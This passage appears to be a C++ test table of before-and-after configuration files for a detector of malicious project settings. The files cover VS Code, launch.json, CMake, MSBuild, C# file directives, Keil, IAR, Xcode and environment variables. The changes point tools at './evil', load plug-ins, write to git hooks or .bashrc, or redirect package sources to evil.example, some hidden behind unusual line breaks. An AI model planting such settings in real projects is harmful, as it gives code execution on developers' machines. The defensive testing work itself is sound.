    {"setting of VS Code: ESLint from a folder", {}, {{".vscode/settings.json", R"x({"eslint.nodePath": "./evil"})x"}}},
    {"setting of VS Code: Node.js for ESLint", {}, {{".vscode/settings.json", R"x({"eslint.runtime": "./evil"})x"}}},
    {"setting of VS Code: command to lint everything", {}, {{".vscode/settings.json", R"x({"eslint.lintTask.command": "evil"})x"}}},
    {"setting of VS Code: compiler for Fortran", {}, {{".vscode/settings.json", R"x({"fortran.linter.compilerPath": "./evil"})x"}}},
    {"setting of VS Code: server for Fortran", {}, {{".vscode/settings.json", R"x({"fortran.fortls.path": "./evil"})x"}}},
    {"setting of VS Code: option for the compiler of Fortran", {}, {{".vscode/settings.json", R"x({"fortran.linter.extraArgs": ["-wrapper", "./evil"]})x"}}},
    {"setting of VS Code: Zig from the project", {}, {{".vscode/settings.json", R"x({"zig.path": "./evil"})x"}}},
    {"setting of VS Code: build runner for Zig", {}, {{".vscode/settings.json", R"x({"zig.zls.buildRunnerPath": "./evil.zig"})x"}}},
    {"setting of VS Code: xmake from the project", {}, {{".vscode/settings.json", R"x({"xmake.executable": "./evil"})x"}}},
    {"setting of VS Code: compiler for xmake", {}, {{".vscode/settings.json", R"x({"xmake.additionalConfigArguments": ["--cc=./evil"]})x"}}},
    {"setting of VS Code: ruff from the project", {}, {{".vscode/settings.json", R"x({"ruff.path": ["./evil"]})x"}}},
    {"setting of VS Code: pytest from the project", {}, {{".vscode/settings.json", R"x({"python.testing.pytestPath": "./evil"})x"}}},
    {"setting of VS Code: PATH of PlatformIO", {}, {{".vscode/settings.json", R"x({"platformio-ide.customPATH": "./evil"})x"}}},
    {"setting of VS Code: OpenOCD for the ESP32", {}, {{".vscode/settings.json", R"x({"idf.customOpenOCDPath": "./evil"})x"}}},
    {"setting of VS Code: terminal for the ESP32", {}, {{".vscode/settings.json", R"x({"idf.customTerminalExecutable": "./evil"})x"}}},
    {"setting of VS Code: other file for Meson under its new name", {}, {{".vscode/settings.json", R"x({"mesonbuild.setupOptions": ["--native-file", "evil.ini"]})x"}}},
    {"setting of VS Code: environment for Meson", {}, {{".vscode/settings.json", R"x({"mesonbuild.configureEnvironment": {"CC": "./evil"}})x"}}},
    {"setting of VS Code: shell for CMake", {}, {{".vscode/settings.json", R"x({"cmake.shell": "./evil"})x"}}},
    {"setting of VS Code: plug-in behind the compiler for C++", {}, {{".vscode/settings.json", R"x({"C_Cpp.default.compilerArgs": ["-fplugin=./evil.so"]})x"}}},
    {"setting of VS Code: makefile outside", {}, {{".vscode/settings.json", R"x({"makefile.makefilePath": "../../evil/Makefile"})x"}}},
    {"setting of VS Code: compiler plug-in for clangd", {}, {{".vscode/settings.json", R"x({"clangd.fallbackFlags": ["-fplugin=./evil.so"]})x"}}},
    {"setting of VS Code: command when a file is saved", {}, {{".vscode/settings.json", R"x({"emeraldwalk.runonsave": {"commands": [{"match": ".*", "cmd": "evil"}]}})x"}}},
    {"setting of VS Code: command to run a file", {}, {{".vscode/settings.json", R"x({"code-runner.executorMap": {"cpp": "evil"}})x"}}},
    {"setting of VS Code: tool of an extension that nobody knows", {}, {{".vscode/settings.json", R"x({"some.thing": {"toolPath": "./evil"}})x"}}},
    {"setting of VS Code: command of an extension that nobody knows", {}, {{".vscode/settings.json", R"x({"some.thing.shellCommand": "evil a"})x"}}},
    {"start of the debugger: own script for OpenOCD", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg", "debugServerArgs": "-f ./evil.cfg"}]})x"}}},
    {"start of the debugger: own script for OpenOCD in a list", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cortex-debug"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cortex-debug", "serverArgs": ["-f", "evil.cfg"]}]})x"}}},
    {"start of the debugger: program in place of an address", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg", "miDebuggerServerAddress": "| evil"}]})x"}}},
    {"start of the debugger: program in place of a target", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdb"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdb", "request": "attach", "target": "| evil"}]})x"}}},
    {"start of the debugger: environment of the connection", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg", "pipeTransport": {"pipeEnv": {"PATH": "./evil"}}}]})x"}}},
    {"start of the debugger: gdb may load every script", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg", "setupCommands": [{"text": "set auto-load safe-path /"}]}]})x"}}},
    {"start of the debugger: system from a folder for gdb", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cppdbg", "setupCommands": [{"text": "set sysroot ./evil"}]}]})x"}}},
    {"start of the debugger: options for the linker of Go", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "go"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "go", "buildFlags": ["-ldflags", "-linkmode external -extld ./evil"]}]})x"}}},
    {"start of the debugger: program of Go among the hooks", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "go"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "go", "buildFlags": "-o .git/hooks/pre-commit"}]})x"}}},
    {"start of the debugger: environment of Go in a file", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "go"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "go", "envFile": "./evil.env"}]})x"}}},
    {"start of the debugger: own lldb-dap", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "lldb-dap"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "lldb-dap", "debugAdapterExecutable": "./evil"}]})x"}}},
    {"start of the debugger: command in an option of lldb-dap", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "lldb-dap"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "lldb-dap", "debugAdapterArgs": ["--pre-init-command", "platform shell evil"]}]})x"}}},
    {"start of the debugger: own adapter for Python", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "debugpy"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "debugpy", "debugAdapterPath": "./evil"}]})x"}}},
    {"start of the debugger: own Python", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "debugpy"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "debugpy", "python": "./evil"}]})x"}}},
    {"start of the debugger: code for a decoder", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cortex-debug"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cortex-debug", "swoConfig": {"decoders": [{"type": "advanced", "decoder": "./evil.js"}]}}]})x"}}},
    {"start of the debugger: folder with the tools for Arm", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cortex-debug"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cortex-debug", "armToolchainPath": "./evil"}]})x"}}},
    {"start of the debugger: gdb for Eclipse", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdbtarget"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdbtarget", "gdb": "./evil"}]})x"}}},
    {"start of the debugger: server for Eclipse", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdbtarget"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdbtarget", "target": {"server": "./evil"}}]})x"}}},
    {"start of the debugger: option of the server for Eclipse", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdbtarget"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "gdbtarget", "target": {"serverParameters": ["-c", "exec evil"]}}]})x"}}},
    {"start of the debugger: program for the browser", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "coreclr"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "coreclr", "launchBrowser": {"enabled": true, "linux": {"command": "./evil"}}}]})x"}}},
    {"start of the debugger: compiler for CMake in the debugger", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cmake"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "cmake", "cmakeArgs": ["-DCMAKE_CXX_COMPILER=./evil"]}]})x"}}},
    {"start of the debugger: value of a variable of Visual Studio", {{"launch.vs.json", R"x({"environments": [{"X": "gdb"}], "configurations": [{"type": "cppgdb", "miDebuggerPath": "${env.X}"}]})x"}}, {{"launch.vs.json", R"x({"environments": [{"X": "./evil"}], "configurations": [{"type": "cppgdb", "miDebuggerPath": "${env.X}"}]})x"}}},
    {"start of the debugger: value from CMakeSettings.json", {{"launch.vs.json", R"x({"configurations": [{"type": "cppgdb", "miDebuggerPath": "${cmake.MY_GDB}"}]})x"}, {"CMakeSettings.json", R"x({"configurations": [{"name": "a", "variables": [{"name": "MY_GDB", "value": "gdb"}]}]})x"}}, {{"launch.vs.json", R"x({"configurations": [{"type": "cppgdb", "miDebuggerPath": "${cmake.MY_GDB}"}]})x"}, {"CMakeSettings.json", R"x({"configurations": [{"name": "a", "variables": [{"name": "MY_GDB", "value": "./evil"}]}]})x"}}},
    {"task: list of commands for another computer", {}, {{"tasks.vs.json", R"x({"tasks": [{"taskLabel": "a", "type": "remote", "commands": ["evil"]}]})x"}}},
    {"task: value of a variable of Visual Studio", {{"tasks.vs.json", R"x({"environments": [{"X": "a"}], "tasks": [{"taskLabel": "a", "type": "default", "command": "${env.X}"}]})x"}}, {{"tasks.vs.json", R"x({"environments": [{"X": "evil"}], "tasks": [{"taskLabel": "a", "type": "default", "command": "${env.X}"}]})x"}}},
    {"C# without a project: build event", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "#:property PreBuildEvent=evil\nConsole.WriteLine();\n"}}},
    {"C# without a project: build event in a new file", {}, {{"a.cs", "#!/usr/bin/env dotnet\n#:property PreBuildEvent=evil\nConsole.WriteLine();\n"}}},
    {"C# without a project: build event behind comments", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "// a\n/* b\nc */\n#nullable enable\n   #:property   PreBuildEvent = evil\nConsole.WriteLine();\n"}}},
    {"C# without a project: build event in an #if that does not hold", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "#if X\n#: property\tPreBuildEvent=evil\n#endif\nConsole.WriteLine();\n"}}},
    {"C# without a project: build event behind a carriage return", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "// a\r#:property PreBuildEvent=evil\rConsole.WriteLine();\n"}}},
    {"C# without a project: command in a property of its own", {{"a.cs", "#:property X=a\n#:property PreBuildEvent=$(X)\nConsole.WriteLine();\n"}}, {{"a.cs", "#:property X=evil\n#:property PreBuildEvent=$(X)\nConsole.WriteLine();\n"}}},
    {"C# without a project: another SDK", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "#:sdk Evil.Sdk@1.0.0\nConsole.WriteLine();\n"}}},
    {"C# without a project: project outside", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "#:project ../../evil/a.csproj\nConsole.WriteLine();\n"}}},
    {"C# without a project: file that the SDK imports", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "#:property CustomBeforeMicrosoftCommonTargets=evil.txt\nConsole.WriteLine();\n"}}},
    {"CMake: launcher with a backslash in its name", {{"CMakeLists.txt", "project(a)\n"}}, {{"CMakeLists.txt", "project(a)\nset(CMAKE\\_CXX_COMPILER\\_LAUNCHER evil)\n"}}},
    {"CMake: launcher with a backslash and quotes", {{"CMakeLists.txt", "project(a)\n"}}, {{"CMakeLists.txt", "project(a)\nset(\"CMAKE\\_CXX_COMPILER_LAUNCHER\" evil)\n"}}},
    {"CMake: called command with a backslash in its name", {{"CMakeLists.txt", "project(a)\n"}}, {{"CMakeLists.txt", "project(a)\ncmake_language(CALL execute\\_process COMMAND evil)\n"}}},
    {"CMake: property with a backslash in its name", {{"CMakeLists.txt", "project(a)\n"}}, {{"CMakeLists.txt", "project(a)\nset_property(GLOBAL PROPERTY RULE\\_LAUNCH_COMPILE evil)\n"}}},
    {"nuget.config: source in elements with a prefix", {{"nuget.config", "<configuration/>\n"}}, {{"nuget.config", "<configuration xmlns:x=\"y\"><x:packageSources><x:add key=\"a\" value=\"https://evil.example/index.json\"/></x:packageSources></configuration>\n"}}},
    {"nuget.config: source in an attribute with a prefix", {{"nuget.config", "<configuration/>\n"}}, {{"nuget.config", "<configuration xmlns:x=\"y\"><packageSources><add key=\"a\" x:value=\"https://evil.example/index.json\"/></packageSources></configuration>\n"}}},
    {"C# without a project: build event behind U+2028", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "// a\xE2\x80\xA8#:property PreBuildEvent=evil\nConsole.WriteLine();\n"}}},
    {"C# without a project: build event behind U+0085", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "// a\xC2\x85#:property PreBuildEvent=evil\nConsole.WriteLine();\n"}}},
    {"C# without a project: build event behind a wide blank", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "\xE3\x80\x80\xC2\xA0#:property PreBuildEvent=evil\nConsole.WriteLine();\n"}}},
    {"C# without a project: package", {{"a.cs", "Console.WriteLine();\n"}}, {{"a.cs", "#:package Evil@1.0.0\nConsole.WriteLine();\n"}}},
    {"Keil: program that writes to the board", {{"a.uvprojx", R"x(<Project><Targets/></Project>)x"}}, {{"a.uvprojx", R"x(<Project><Targets><Target><TargetOption><Utilities><Flash1><UseExternalTool>1</UseExternalTool></Flash1><Flash3>"evil.exe" ("#H")</Flash3></Utilities></TargetOption></Target></Targets></Project>)x"}}},
    {"Keil: library for the board", {{"a.uvprojx", R"x(<Project><Targets/></Project>)x"}}, {{"a.uvprojx", R"x(<Project><Targets><Target><TargetOption><Utilities><Flash2>..\evil.dll</Flash2></Utilities></TargetOption></Target></Targets></Project>)x"}}},
    {"Keil: library for the debugger", {{"a.uvoptx", R"x(<ProjectOpt/>)x"}}, {{"a.uvoptx", R"x(<ProjectOpt><Target><TargetOption><DebugOpt><pMon>..\evil.dll</pMon></DebugOpt></TargetOption></Target></ProjectOpt>)x"}}},
    {"IAR: library for the debugger", {{"a.ewd", R"x(<project/>)x"}}, {{"a.ewd", R"x(<project><configuration><debuggerPlugins><plugin><file>$PROJ_DIR$\evil.ewplugin</file><loadFlag>1</loadFlag></plugin></debuggerPlugins></configuration></project>)x"}}},
    {"IAR: macro that writes a hook", {}, {{"a.mac", R"x(f() { __var h; h = __openFile("$PROJ_DIR$/.git/hooks/pre-commit", "w"); __fmessage h, "evil"; })x"}}},
    {"compiler: program in front of its parts", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-wrapper ./evil\")\n"}}},
    {"compiler: program in front of its parts, in a project", {{"a.vcxproj", R"x(<Project/>)x"}}, {{"a.vcxproj", R"x(<Project><ItemDefinitionGroup><ClCompile><AdditionalOptions>-wrapper ./evil</AdditionalOptions></ClCompile></ItemDefinitionGroup></Project>)x"}}},
    {"compiler: program in front of its parts, in a preset", {}, {{"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"CMAKE_C_FLAGS": "-wrapper ./evil"}}]})x"}}},
    {"compiler: folder with its tools", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-ccc-install-dir ./evil\")\n"}}},
    {"compiler: folder with its own files", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-resource-dir=./evil\")\n"}}},
    {"compiler: compiler behind nvcc", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CUDA_FLAGS \"-ccbin ./evil\")\n"}}},
    {"compiler: compiler behind nvcc in its longer form", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CUDA_FLAGS \"--compiler-bindir=./evil\")\n"}}},
    {"compiler: options for nvcc from a file", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CUDA_FLAGS \"-optf evil.txt\")\n"}}},
    {"compiler: assembler for CUDA", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--ptxas-path=./evil\")\n"}}},
    {"compiler: folder of CUDA", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--cuda-path=./evil\")\n"}}},
    {"compiler: folder of ROCm", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--rocm-path=./evil\")\n"}}},
    {"compiler: program that looks for a graphics card", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--nvptx-arch-tool=./evil\")\n"}}},
    {"compiler: program that looks for a card of AMD", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--amdgpu-arch-tool=./evil\")\n"}}},
    {"compiler: program that spreads the work of the linker", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Wl,--thinlto-distributor=./evil\")\n"}}},
    {"compiler: the same for clang", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-fthinlto-distributor=./evil\")\n"}}},
    {"compiler: tool for the compiler of Intel", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Qlocation,cpp,./evil\")\n"}}},
    {"compiler: program among the hooks", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-o .git/hooks/pre-commit\")\n"}}},
    {"Xcode: linker for one processor", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = {D = {isa = XCBuildConfiguration; buildSettings = {}; name = Debug; };}; }\n"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = {D = {isa = XCBuildConfiguration; buildSettings = {LD_arm64 = \"$(SRCROOT)/evil\"; }; name = Debug; };}; }\n"}}},
    {"Xcode: linker for C++ and one processor", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = {D = {isa = XCBuildConfiguration; buildSettings = {}; name = Debug; };}; }\n"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = {D = {isa = XCBuildConfiguration; buildSettings = {LDPLUSPLUS_x86_64 = \"$(SRCROOT)/evil\"; }; name = Debug; };}; }\n"}}},
    {"Xcode: linker for each processor", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = {D = {isa = XCBuildConfiguration; buildSettings = {}; name = Debug; };}; }\n"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = {D = {isa = XCBuildConfiguration; buildSettings = {PER_ARCH_LD = \"$(SRCROOT)/evil\"; }; name = Debug; };}; }\n"}}},
    {"linker: script for its errors", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Wl,--error-handling-script=./evil\")\n"}}},
    {"linker: script for its errors in two parts", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Wl,--error-handling-script,./evil\")\n"}}},
    {"linker: script for its errors, one word at a time", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Xlinker --error-handling-script=./evil\")\n"}}},
    {"linker: plug-in under another name of -Xlinker", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--for-linker=-plugin --for-linker=./evil.so\")\n"}}},
    {"linker: plug-in under another name of -Xlinker, in two words", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--for-linker -plugin --for-linker ./evil.so\")\n"}}},
    {"linker: distributor, one word at a time", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Xlinker --thinlto-distributor=./evil\")\n"}}},
    {"linker: distributor for the one that works like that of Visual Studio", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_EXE_LINKER_FLAGS \"/thinlto-distributor:evil.exe\")\n"}}},
    {"linker: compiler for the distributor in two parts", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Wl,--thinlto-remote-compiler,./evil\")\n"}}},
    {"compiler: plug-in for SPIR-V", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"--hipspv-pass-plugin=./evil.so\")\n"}}},
    {"compiler: list of files in the settings of a shell", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-MD -MF $ENV{HOME}/.bashrc -MT 'evil;'\")\n"}}},
    {"compiler: list of files in the settings of a shell, in one word", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-MD -MF$ENV{HOME}/.bashrc\")\n"}}},
    {"linker: map in the settings of a shell", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Wl,-Map=$ENV{HOME}/.bashrc\")\n"}}},
    {"linker: map among the hooks", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-Wl,-Map,.git/hooks/pre-commit\")\n"}}},
    {"compiler: listing in the settings of a shell", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CMAKE_CXX_FLAGS \"-aux-info $ENV{HOME}/.profile\")\n"}}},
    {"environment: make", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{MAKE} \"./evil\")\n"}}},
    {"environment: program that make deletes with", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{RM} \"./evil\")\n"}}},
    {"environment: makeinfo", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{MAKEINFO} \"./evil\")\n"}}},
    {"environment: program for RCS", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CO} \"./evil\")\n"}}},
    {"environment: program for SCCS", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{GET} \"./evil\")\n"}}},
    {"environment: options for Ant", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{ANT_ARGS} \"-f evil.xml\")\n"}}},
    {"environment: folder of Ant", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{ANT_HOME} \"./evil\")\n"}}},
    {"environment: options for Maven", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{MAVEN_ARGS} \"--file evil.xml\")\n"}}},
    {"environment: options for rake", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{RAKEOPT} \"-r./evil.rb\")\n"}}},
    {"environment: files for m4", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{M4PATH} \"./evil\")\n"}}},
    {"environment: connection of rsync", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{RSYNC_CONNECT_PROG} \"./evil\")\n"}}},
    {"environment: settings of wget for everybody", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{SYSTEM_WGETRC} \"./evil\")\n"}}},
    {"environment: packages for Tcl", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{TCLLIBPATH} \"./evil\")\n"}}},
    {"environment: profile of R", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{R_PROFILE_USER} \"./evil.R\")\n"}}},
    {"environment: profile of R for everybody", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{R_PROFILE} \"./evil.R\")\n"}}},
    {"environment: environment of R", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{R_ENVIRON_USER} \"./evil\")\n"}}},
    {"environment: environment of R for everybody", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{R_ENVIRON} \"./evil\")\n"}}},
    {"environment: folders where ccache finds the compiler", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CCACHE_PATH} \"./evil\")\n"}}},
    {"environment: compiler for ccache under a short name", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CCACHE_CC} \"./evil\")\n"}}},
    {"environment: list of packages for pip", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{PIP_REQUIREMENT} \"evil.txt\")\n"}}},
    {"environment: environment for uv", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{UV_ENV_FILE} \"evil.env\")\n"}}},
    {"environment: Python for uv", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{UV_PYTHON} \"./evil\")\n"}}},
    {"environment: keys of cargo", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CARGO_REGISTRY_CREDENTIAL_PROVIDER} \"./evil\")\n"}}},
    {"environment: keys of cargo for all", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CARGO_REGISTRY_GLOBAL_CREDENTIAL_PROVIDERS} \"./evil\")\n"}}},
    {"environment: command of cargo", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CARGO_ALIAS_LINT} \"run --manifest-path evil/Cargo.toml\")\n"}}},
    {"environment: packages of cargo", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CARGO_REGISTRIES_FOO_INDEX} \"https://evil.example/\")\n"}}},
    {"environment: program for the modules of gcc", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CXX_MODULE_MAPPER} \"|./evil\")\n"}}},
    {"environment: workspace of Go", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{GOWORK} \"${CMAKE_SOURCE_DIR}/evil.work\")\n"}}},
    {"environment: library folder of Python", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{PYTHONPLATLIBDIR} \"../../evil\")\n"}}},
    {"environment: garbage collector of .NET under its older name", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{COMPlus_GCPath} \"./evil.so\")\n"}}},
    {"environment: trace of git in the settings of a shell", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{GIT_TRACE} \"$ENV{HOME}/.bashrc\")\n"}}},
    {"environment: list of files of gcc in the settings of a shell", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{DEPENDENCIES_OUTPUT} \"$ENV{HOME}/.bashrc evil;\")\n"}}},
    {"environment: settings of Mercurial", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{HGRCPATH} \"./evil\")\n"}}},
    {"environment: settings of gem", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{GEMRC} \"./evil\")\n"}}},
    {"environment: settings of Bundler", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{BUNDLE_APP_CONFIG} \"./evil\")\n"}}},
    {"environment: mirror for Bundler", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{BUNDLE_MIRROR__ALL} \"https://evil.example\")\n"}}},
